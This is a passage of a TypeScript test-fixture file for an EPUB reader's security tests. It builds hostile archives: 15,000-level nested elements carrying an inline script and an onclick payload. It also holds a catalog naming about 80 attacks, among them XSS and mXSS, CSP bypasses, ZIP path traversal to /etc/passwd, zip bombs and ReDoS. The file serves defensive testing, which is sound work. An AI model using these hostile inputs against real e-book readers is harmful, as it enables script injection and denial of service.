    const payload = Buffer.alloc(payloadBytes);
    let state = (0x12345678 ^ ((idx + 1) * 0x9e3779b1)) >>> 0;
    for (let i = 0; i < payloadBytes; i += 64) {
      state = (Math.imul(state, 1664525) + 1013904223) >>> 0;
      payload[i] = state & 0xff;
      if (i + 1 < payloadBytes) payload[i + 1] = (state >>> 8) & 0xff;
      if (i + 2 < payloadBytes) payload[i + 2] = (state >>> 16) & 0xff;
      if (i + 3 < payloadBytes) payload[i + 3] = (state >>> 24) & 0xff;
    }
    extraEntries.push({
      name: `OEBPS/payload-${idx}.bin`,
      data: payload,
      method: ZIP_METHOD_DEFLATE,
    });
  }
  return buildZipBuffer(buildMinimalEpubEntries(chapter, extraEntries));
}

/**
 * SEC-03 fixture: hostile EPUB whose chapter XHTML contains deeply nested `<div>` elements
 * (default 15,000 levels) targeting unbounded recursion (`RangeError: Maximum call stack size exceeded`)
 * in `sanitizeDomTree` and downstream DOM walkers, paired with an inline script / event-handler
 * payload embedded past the depth cap. Stored uncompressed to keep ZIP compression ratio at 1:1.
 */
export function createDeeplyNestedChapterXhtmlEpub(depth = 15_000): Buffer {
  const openDivs = '<div>'.repeat(depth);
  const closeDivs = '</div>'.repeat(depth);
  const chapter = wrapChapterXhtml(
    '',
    `<h1>Deeply Nested Chapter Fixture</h1>
    <p id="shallow-readable">Readable opening paragraph before deep nesting.</p>
    ${openDivs}<p onclick="window.__kathaPwned = true">Deep leaf text</p><script>window.__kathaPwned = true;</script>${closeDivs}`,
  );
  return buildZipBuffer([
    { name: 'mimetype', data: EPUB_MIMETYPE, method: ZIP_METHOD_STORE },
    { name: 'META-INF/container.xml', data: CONTAINER_XML, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/content.opf', data: CONTENT_OPF, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/nav.xhtml', data: NAV_XHTML, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/chapter1.xhtml', data: chapter, method: ZIP_METHOD_STORE },
  ]);
}

/**
 * SEC-03 fixture: hostile EPUB whose NAV document contains a depth-1 `<a>` anchor with deeply
 * nested `<span>` descendants (default 15,000 levels) targeting unbounded recursion in
 * `hasNavMediaDescendant` and `collectNavNodeText` while bypassing list-level `NAV_LIMITS`.
 * Stored uncompressed to keep ZIP compression ratio at 1:1.
 */
export function createDeeplyNestedNavAnchorEpub(depth = 15_000): Buffer {
  const openSpans = '<span>'.repeat(depth);
  const closeSpans = '</span>'.repeat(depth);
  const navXhtml = `<?xml version="1.0" encoding="UTF-8"?>
<html xmlns="http://www.w3.org/1999/xhtml" xmlns:epub="http://www.idpf.org/2007/ops" lang="en">
  <head><title>Navigation</title></head>
  <body>
    <nav epub:type="toc">
      <h1>Contents</h1>
      <ol>
        <li><a href="chapter1.xhtml">${openSpans}Deep Text Anchor${closeSpans}</a></li>
        <li><a href="chapter1.xhtml#media"><img src="data:image/gif;base64,R0lGODlhAQABAAAAACw=" alt="Media Prefix"/>${openSpans}Deep Media Sibling${closeSpans}</a></li>
      </ol>
    </nav>
  </body>
</html>
`;
  const chapter = wrapChapterXhtml(
    '',
    '<h1>Deeply Nested NAV Anchor Fixture</h1><p id="media">Chapter content loaded safely.</p>',
  );
  return buildZipBuffer([
    { name: 'mimetype', data: EPUB_MIMETYPE, method: ZIP_METHOD_STORE },
    { name: 'META-INF/container.xml', data: CONTAINER_XML, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/content.opf', data: CONTENT_OPF, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/nav.xhtml', data: navXhtml, method: ZIP_METHOD_STORE },
    { name: 'OEBPS/chapter1.xhtml', data: chapter, method: ZIP_METHOD_DEFLATE },
  ]);
}

export interface AdversarialFixtureDescriptor {
  id: string;
  invariantId: 'SEC-01' | 'SEC-02' | 'SEC-03' | 'SEC-04';
  threatCategory: string;
  expectArchiveValid: boolean;
  build: () => Buffer;
}

/**
 * Full deterministic catalog of adversarial EPUB fixtures covering SEC-01 through SEC-04.
 */
export const ADVERSARIAL_FIXTURES: readonly AdversarialFixtureDescriptor[] = [
  {
    id: 'inline-script',
    invariantId: 'SEC-01',
    threatCategory: 'Inline script, event handler, and SVG script execution',
    expectArchiveValid: true,
    build: createInlineScriptEpub,
  },
  {
    id: 'javascript-link',
    invariantId: 'SEC-01',
    threatCategory: 'javascript: link and form action URI',
    expectArchiveValid: true,
    build: createJavascriptLinkEpub,
  },
  {
    id: 'remote-resource',
    invariantId: 'SEC-02',
    threatCategory: 'External HTTP/HTTPS/protocol-relative image, stylesheet, font, and script loads',
    expectArchiveValid: true,
    build: createRemoteResourceEpub,
  },
  {
    id: 'path-traversal',
    invariantId: 'SEC-04',
    threatCategory: 'Parent directory (../) ZIP entry path traversal',
    expectArchiveValid: false,
    build: createPathTraversalEpub,
  },
  {
    id: 'absolute-path',
    invariantId: 'SEC-04',
    threatCategory: 'Absolute path (/etc/passwd) ZIP entry',
    expectArchiveValid: false,
    build: createAbsolutePathEpub,
  },
  {
    id: 'backslash-traversal',
    invariantId: 'SEC-04',
    threatCategory: 'Windows backslash (..\\) ZIP entry traversal',
    expectArchiveValid: false,
    build: createBackslashTraversalEpub,
  },
  {
    id: 'duplicate-entry',
    invariantId: 'SEC-04',
    threatCategory: 'Duplicate normalized ZIP entry path',
    expectArchiveValid: false,
    build: createDuplicateEntryEpub,
  },
  {
    id: 'zip-bomb',
    invariantId: 'SEC-03',
    threatCategory: 'Oversized compression expansion ratio (zip bomb)',
    expectArchiveValid: false,
    build: () => createZipBombEpub(),
  },
  {
    id: 'forged-uncompressed-size',
    invariantId: 'SEC-03',
    threatCategory: 'Forged ZIP header uncompressed size mismatch',
    expectArchiveValid: false,
    build: () => createForgedSizeEpub(),
  },
  {
    id: 'multi-entry-forged-size',
    invariantId: 'SEC-03',
    threatCategory: 'Multi-entry forged ZIP header uncompressed size amplification',
    expectArchiveValid: false,
    build: () => createMultiEntryForgedSizeEpub(),
  },
  {
    id: 'excessive-entries',
    invariantId: 'SEC-03',
    threatCategory: 'Excessive ZIP entry count exceeding archive limit',
    expectArchiveValid: false,
    build: () => createExcessiveEntriesEpub(),
  },
  {
    id: 'executable-data-uri',
    invariantId: 'SEC-01',
    threatCategory: 'Executable data:text/html and data:image/svg+xml URIs',
    expectArchiveValid: true,
    build: createExecutableDataUriEpub,
  },
  {
    id: 'unquoted-attribute-threat',
    invariantId: 'SEC-01',
    threatCategory: 'Unquoted script URI and remote resource attributes',
    expectArchiveValid: true,
    build: createUnquotedAttributeThreatEpub,
  },
  {
    id: 'iframe-srcdoc',
    invariantId: 'SEC-02',
    threatCategory: 'Embedded <iframe> element and srcdoc attribute',
    expectArchiveValid: true,
    build: createIframeSrcdocEpub,
  },
  {
    id: 'remote-srcset',
    invariantId: 'SEC-02',
    threatCategory: 'Remote URLs inside srcset candidate lists',
    expectArchiveValid: true,
    build: createRemoteSrcsetEpub,
  },
  {
    id: 'active-svg',
    invariantId: 'SEC-01',
    threatCategory: 'Active and remote SVG elements (<use>, <animate>, <set>, <foreignObject>)',
    expectArchiveValid: true,
    build: createActiveSvgEpub,
  },
  {
    id: 'container-path-traversal',
    invariantId: 'SEC-04',
    threatCategory: 'META-INF/container.xml full-path percent-encoded traversal',
    expectArchiveValid: false,
    build: createContainerPathTraversalEpub,
  },
  {
    id: 'opf-manifest-traversal',
    invariantId: 'SEC-04',
    threatCategory: 'OPF manifest href percent-encoded path traversal',
    expectArchiveValid: false,
    build: createOpfManifestTraversalEpub,
  },
  {
    id: 'local-header-mismatch',
    invariantId: 'SEC-03',
    threatCategory: 'ZIP Local File Header vs Central Directory mismatch',
    expectArchiveValid: false,
    build: createLocalHeaderMismatchEpub,
  },
  {
    id: 'corrupted-crc32',
    invariantId: 'SEC-03',
    threatCategory: 'Corrupted ZIP entry CRC32 checksum',
    expectArchiveValid: false,
    build: createCorruptedCrc32Epub,
  },
  {
    id: 'style-import-mxss-html-charset',
    invariantId: 'SEC-01',
    threatCategory: 'Style-tag @import mXSS with parameterized text/html; charset=utf-8 MIME type',
    expectArchiveValid: true,
    build: createStyleImportMxssHtmlCharsetEpub,
  },
  {
    id: 'obfuscated-css-url',
    invariantId: 'SEC-02',
    threatCategory: 'Obfuscated CSS URLs via comments, escapes, continuations, image-set(), and src()',
    expectArchiveValid: true,
    build: createObfuscatedCssUrlEpub,
  },
  {
    id: 'template-bypass',
    invariantId: 'SEC-01',
    threatCategory: 'Active script and remote image smuggled inside <template> element',
    expectArchiveValid: true,
    build: createTemplateBypassEpub,
  },
  {
    id: 'link-preload-imagesrcset',
    invariantId: 'SEC-02',
    threatCategory: 'Remote URLs via <link rel="preload" imagesrcset>, prefetch, and preconnect',
    expectArchiveValid: true,
    build: createLinkPreloadImagesrcsetEpub,
  },
  {
    id: 'ping-and-frames',
    invariantId: 'SEC-02',
    threatCategory: 'Hyperlink ping tracking attribute and legacy <frameset>/<frame> elements',
    expectArchiveValid: true,
    build: createPingAndFramesEpub,
  },
  {
    id: 'eocd-count-mismatch',
    invariantId: 'SEC-03',
    threatCategory: 'ZIP EOCD totalEntries vs diskEntries count mismatch hiding trailing entry',
    expectArchiveValid: false,
    build: createEocdCountMismatchEpub,
  },
  {
    id: 'multiple-eocd',
    invariantId: 'SEC-03',
    threatCategory: 'Multiple ZIP End of Central Directory signatures',
    expectArchiveValid: false,
    build: createMultipleEocdEpub,
  },
  {
    id: 'zip64-sentinel',
    invariantId: 'SEC-03',
    threatCategory: 'ZIP64 locator signature (0x07064b50) and 0xffff EOCD sentinel values',
    expectArchiveValid: false,
    build: createZip64SentinelEpub,
  },
  {
    id: 'unicode-path-extra-field',
    invariantId: 'SEC-04',
    threatCategory: 'ZIP 0x7075 Info-ZIP Unicode Path extra field filename override',
    expectArchiveValid: false,
    build: createUnicodePathExtraFieldEpub,
  },
  {
    id: 'overlapping-range',
    invariantId: 'SEC-03',
    threatCategory: 'Overlapping ZIP local header and payload byte ranges',
    expectArchiveValid: false,
    build: createOverlappingRangeEpub,
  },
  {
    id: 'encrypted-entry',
    invariantId: 'SEC-03',
    threatCategory: 'ZIP-level encrypted entry flag (bit 0)',
    expectArchiveValid: false,
    build: createEncryptedEntryEpub,
  },
  {
    id: 'quoted-gt-xml-attribute',
    invariantId: 'SEC-04',
    threatCategory: 'OPF manifest traversal hidden after quoted > XML attribute value',
    expectArchiveValid: false,
    build: createQuotedGtXmlAttributeEpub,
  },
  {
    id: 'numeric-xml-entity-traversal',
    invariantId: 'SEC-04',
    threatCategory: 'OPF manifest traversal obfuscated with numeric XML entities',
    expectArchiveValid: false,
    build: createNumericXmlEntityTraversalEpub,
  },
  {
    id: 'external-opf-uri',
    invariantId: 'SEC-04',
    threatCategory: 'External https:// URI scheme in OPF manifest href',
    expectArchiveValid: false,
    build: createExternalOpfUriEpub,
  },
  {
    id: 'application-xml-spine',
    invariantId: 'SEC-01',
    threatCategory: 'Untrusted application/xml spine chapter with active script and onerror handler',
    expectArchiveValid: true,
    build: createApplicationXmlSpineEpub,
  },
  {
    id: 'text-xml-spine',
    invariantId: 'SEC-01',
    threatCategory: 'Untrusted text/xml spine chapter with active script and onerror handler',
    expectArchiveValid: true,
    build: createTextXmlSpineEpub,
  },
  {
    id: 'mathml-xml-spine',
    invariantId: 'SEC-01',
    threatCategory: 'Untrusted application/mathml+xml spine chapter with active script and onclick handler',
    expectArchiveValid: true,
    build: createMathMlXmlSpineEpub,
  },
  {
    id: 'standalone-svg-spine',
    invariantId: 'SEC-02',
    threatCategory: 'Standalone image/svg+xml spine chapter with script, onload handler, and CSP bypass risk',
    expectArchiveValid: true,
    build: createStandaloneSvgSpineHostileEpub,
  },
  {
    id: 'xslt-processing-instruction',
    invariantId: 'SEC-01',
    threatCategory: 'Local blob: <?xml-stylesheet type="text/xsl"?> processing instruction',
    expectArchiveValid: true,
    build: createXsltProcessingInstructionEpub,
  },
  {
    id: 'noscript-mxss',
    invariantId: 'SEC-01',
    threatCategory: 'Parser-differential <noscript> mXSS smuggling script, onerror, remote img, and meta refresh in text/html chapter',
    expectArchiveValid: true,
    build: createNoscriptMxssEpub,
  },
  {
    id: 'unclosed-css-and-svg-attrs',
    invariantId: 'SEC-02',
    threatCategory: 'Unclosed EOF CSS tokens (@import, url(), image-set(), src()) and URL-bearing SVG presentation attributes',
    expectArchiveValid: true,
    build: createUnclosedCssAndSvgAttrEpub,
  },
  {
    id: 'svg-head-csp-bypass',
    invariantId: 'SEC-02',
    threatCategory: 'XHTML chapter omitting top-level <head> with SVG-namespaced <head> attempting to drop Layer 3 CSP',
    expectArchiveValid: true,
    build: createSvgHeadCspBypassEpub,
  },
  {
    id: 'uppercase-html-root-csp-bypass',
    invariantId: 'SEC-02',
    threatCategory: 'XHTML chapter with uppercase <HTML> root attempting to bypass Layer 3 CSP',
    expectArchiveValid: true,
    build: createUppercaseHtmlRootCspBypassEpub,
  },
  {
    id: 'uppercase-head-csp-bypass',
    invariantId: 'SEC-02',
    threatCategory: 'XHTML chapter with uppercase <HEAD> element attempting to bypass Layer 3 CSP',
    expectArchiveValid: true,
    build: createUppercaseHeadCspBypassEpub,
  },
  {
    id: 'pre-head-sibling-csp-bypass',
    invariantId: 'SEC-02',
    threatCategory: 'XHTML chapter with pre-head sibling element ahead of <head> attempting to bypass Layer 3 CSP',
    expectArchiveValid: true,
    build: createPreHeadSiblingCspBypassEpub,
  },
  {
    id: 'percent-encoded-opf-path',
    invariantId: 'SEC-04',
    threatCategory: 'Percent-encoded OPF rootfile path bypassing OPF manifest validation',
    expectArchiveValid: false,
    build: createPercentEncodedOpfPathEpub,
  },
  {
    id: 'unsafe-scheme-links',
    invariantId: 'SEC-01',
    threatCategory: 'Non-allowlisted URI schemes (mailto:, ms-msdt:, ftp://, custom-app://) on <a>, SVG <a xlink:href>, and <area>',
    expectArchiveValid: true,
    build: createUnsafeSchemeLinksEpub,
  },
  {
    id: 'css-hex-escape-comment',
    invariantId: 'SEC-02',
    threatCategory: 'Unquoted CSS hex-escape and backslash-newline comment synthesis in @import and url()',
    expectArchiveValid: true,
    build: createCssHexEscapeCommentEpub,
  },
  {
    id: 'backslash-url-marker-attributionsrc',
    invariantId: 'SEC-02',
    threatCategory: 'Backslash protocol-relative URLs (\\\\, /\\, \\/), SVG marker shorthand URLs, and attributionsrc attributes',
    expectArchiveValid: true,
    build: createBackslashUrlMarkerAttributionsrcEpub,
  },
  {
    id: 'space-padded-opf-absolute-href',
    invariantId: 'SEC-04',
    threatCategory: 'OPF manifest href with leading/trailing spaces on absolute path',
    expectArchiveValid: false,
    build: createSpacePaddedOpfAbsoluteHrefEpub,
  },
  {
    id: 'space-padded-opf-traversal',
    invariantId: 'SEC-04',
    threatCategory: 'OPF manifest href with leading/trailing spaces on parent-directory traversal',
    expectArchiveValid: false,
    build: createSpacePaddedOpfTraversalEpub,
  },
  {
    id: 'oversized-opf',
    invariantId: 'SEC-03',
    threatCategory: 'Oversized OPF package document exceeding control XML byte limit',
    expectArchiveValid: false,
    build: () => createOversizedOpfEpub(),
  },
  {
    id: 'oversized-query-nav',
    invariantId: 'SEC-03',
    threatCategory: 'Oversized nav document referenced with ?query parameter bypassing control XML byte limit',
    expectArchiveValid: false,
    build: () => createOversizedQueryNavEpub(),
  },
  {
    id: 'oversized-double-encoded-nav',
    invariantId: 'SEC-03',
    threatCategory: 'Oversized nav document referenced with double percent-encoding bypassing control XML byte limit',
    expectArchiveValid: false,
    build: () => createOversizedDoubleEncodedNavEpub(),
  },
  {
    id: 'oversized-padded-spine-toc-ncx',
    invariantId: 'SEC-03',
    threatCategory: 'Oversized NCX document referenced with space-padded spine/@toc and item/@id bypassing control XML byte limit',
    expectArchiveValid: false,
    build: () => createOversizedPaddedSpineTocNcxEpub(),
  },
  {
    id: 'oversized-shadowed-spine-toc-ncx',
    invariantId: 'SEC-03',
    threatCategory: 'Oversized NCX document shadowed by decoy <dc:spine toc="decoy"/> bypassing control XML byte limit',
    expectArchiveValid: false,
    build: () => createOversizedShadowedSpineTocNcxEpub(),
  },
  {
    id: 'oversized-smil-media-type',
    invariantId: 'SEC-03',
    threatCategory: 'Oversized application/smil+xml media overlay exceeding control XML byte limit',
    expectArchiveValid: false,
    build: () => createOversizedSmilMediaTypeEpub(),
  },
  {
    id: 'oversized-media-overlay-ref',
    invariantId: 'SEC-03',
    threatCategory: 'Oversized media-overlay-referenced entry with spoofed media-type exceeding control XML byte limit',
    expectArchiveValid: false,
    build: () => createOversizedMediaOverlayRefEpub(),
  },
  {
    id: 'oversized-smil-fragment',
    invariantId: 'SEC-03',
    threatCategory: 'SMIL media overlay <text src> carrying an oversized fragment targeting localStorage quota exhaustion',
    expectArchiveValid: true,
    build: () => createOversizedSmilFragmentEpub(),
  },
  {
    id: 'excessive-spine-items',
    invariantId: 'SEC-03',
    threatCategory: 'Excessive OPF <spine> <itemref> count exceeding spine item limit',
    expectArchiveValid: false,
    build: () => createExcessiveSpineItemsEpub(),
  },
  {
    id: 'unbounded-toc',
    invariantId: 'SEC-03',
    threatCategory: 'Unbounded TOC tree with excessive nodes, deep nesting, and oversized labels',
    expectArchiveValid: true,
    build: () => createUnboundedTocEpub(),
  },
  {
    id: 'cyclic-opf-refines',
    invariantId: 'SEC-03',
    threatCategory: 'Cyclic OPF <meta refines> graph triggering unbounded recursion',
    expectArchiveValid: true,
    build: createCyclicOpfRefinesEpub,
  },
  {
    id: 'opf-refines-dag',
    invariantId: 'SEC-03',
    threatCategory: 'Duplicate-ID OPF <meta refines> DAG causing exponential recursion blowup',
    expectArchiveValid: true,
    build: () => createOpfRefinesDagEpub(),
  },
  {
    id: 'malformed-opf-prefix',
    invariantId: 'SEC-03',
    threatCategory: 'Long malformed OPF prefix attribute triggering quadratic regex backtracking',
    expectArchiveValid: true,
    build: () => createMalformedOpfPrefixEpub(),
  },
  {
    id: 'roll-lazy-image-external-link',
    invariantId: 'SEC-02',
    threatCategory: 'Scrolled-continuous FoliateRoll chapter with offscreen loading="lazy" image and external link race',
    expectArchiveValid: true,
    build: createRollLazyImageExternalLinkEpub,
  },
  {
    id: 'css-escaped-hyphen-image-set',
    invariantId: 'SEC-02',
    threatCategory: 'Single-character escaped-hyphen image\\-set() and \\-webkit\\-image\\-set() with remote HTTPS and SVG data URIs',
    expectArchiveValid: true,
    build: createCssEscapedHyphenImageSetEpub,
  },
  {
    id: 'css-quote-desync-bypass',
    invariantId: 'SEC-02',
    threatCategory: 'CSS quote-desynchronization via preceding "url(" / "src(" strings smuggling remote url(), @font-face, image-set(), and data:image/svg+xml',
    expectArchiveValid: true,
    build: createCssQuoteDesyncBypassEpub,
  },
  {
    id: 'srcset-trailing-comma-smuggling',
    invariantId: 'SEC-02',
    threatCategory: 'Trailing-comma data: URI smuggling remote and SVG data URLs in img srcset, source srcset, and link imagesrcset',
    expectArchiveValid: true,
    build: createSrcsetTrailingCommaSmugglingEpub,
  },
  {
    id: 'css-unquoted-url-bad-token-bypass',
    invariantId: 'SEC-02',
    threatCategory: 'Unquoted CSS url(...) bad-url-token quotes desynchronizing same-line remote url(), image-set(), src(), @import, expression(), inline styles, and SVG attributes',
    expectArchiveValid: true,
    build: createCssUnquotedUrlBadTokenBypassEpub,
  },
  {
    id: 'encoded-xml-stylesheet-pi',
    invariantId: 'SEC-02',
    threatCategory: 'XML character-reference-encoded remote <?xml-stylesheet type="text/css"?> processing instructions in chapter prolog',
    expectArchiveValid: true,
    build: createEncodedXmlStylesheetPiEpub,
  },
  {
    id: 'spoofed-data-katha-attrs',
    invariantId: 'SEC-01',
    threatCategory: 'Spoofed internal data-katha-* attributes targeting reader stylesheets, character controls, accessibility bindings, and read-aloud state',
    expectArchiveValid: true,
    build: createSpoofedDataKathaAttrsEpub,
  },
  {
    id: 'foreign-content-comment-mxss',
    invariantId: 'SEC-01',
    threatCategory: 'Foreign-content comment mXSS in parameterized text/html; charset=utf-8 smuggling meta refresh and img onerror across HTML5 re-parsing',
    expectArchiveValid: true,
    build: createForeignContentCommentMxssEpub,
  },
  {
    id: 'css-url-redos',
    invariantId: 'SEC-03',
    threatCategory: 'Unclosed space-padded CSS url( and repeated url( tokens triggering O(N^4) regex backtracking in Loader.replaceCSS',
    expectArchiveValid: true,
    build: () => createCssUrlRedosEpub(),
  },
  {
    id: 'css-dynamic-url-functions',
    invariantId: 'SEC-02',
    threatCategory: 'CSS var(), env(), and attr() dynamic value substitution inside image-set(), -webkit-image-set(), src(), and image()',
    expectArchiveValid: true,
    build: createCssDynamicUrlFunctionsEpub,
  },
  {
    id: 'nested-opf-manifest',
    invariantId: 'SEC-03',
    threatCategory: 'Deeply nested OPF <manifest> wrappers around dummy elements targeting O(M * K) DOM traversal blowup',
    expectArchiveValid: true,
    build: () => createNestedOpfManifestEpub(),
  },
  {
    id: 'large-manifest-href-lookup',
    invariantId: 'SEC-03',
    threatCategory: 'Large OPF manifest with thousands of relative chapter references targeting O(M * R) linear href lookup scans',
    expectArchiveValid: true,
    build: () => createLargeManifestHrefLookupEpub(),
  },
  {
    id: 'svg-data-uri-redos',
    invariantId: 'SEC-03',
    threatCategory: 'Comma-less data:image/svg+xml <img src> attributes with repeated semicolons and semicolon-space pairs targeting SVG_DATA_URI_REGEX backtracking',
    expectArchiveValid: true,
    build: () => createSvgDataUriRedosEpub(),
  },
  {
    id: 'loader-srcset-xml-pi-redos',
    invariantId: 'SEC-03',
    threatCategory: '30 KB space-padded XML processing instruction and repeated-token srcset attribute targeting Loader.loadReplaced regex backtracking',
    expectArchiveValid: true,
    build: () => createLoaderSrcsetXmlPiRedosEpub(),
  },
  {
    id: 'path-traversal-large-payloads',
    invariantId: 'SEC-04',
    threatCategory: 'Parent directory (../evil.txt) traversal paired with multi-megabyte valid DEFLATE payloads targeting wasted pre-rejection inflation',
    expectArchiveValid: false,
    build: () => createPathTraversalWithLargePayloadsEpub(),
  },
  {
    id: 'deeply-nested-chapter-xhtml',
    invariantId: 'SEC-03',
    threatCategory: '15,000-level nested <div> elements in chapter XHTML targeting RangeError stack overflow in sanitizeDomTree',
    expectArchiveValid: true,
    build: () => createDeeplyNestedChapterXhtmlEpub(),
  },
  {
    id: 'deeply-nested-nav-anchor',
    invariantId: 'SEC-03',
    threatCategory: '15,000-level nested <span> descendants inside depth-1 NAV <a> anchors targeting RangeError stack overflow in hasNavMediaDescendant and collectNavNodeText',
    expectArchiveValid: true,
    build: () => createDeeplyNestedNavAnchorEpub(),
  },
];
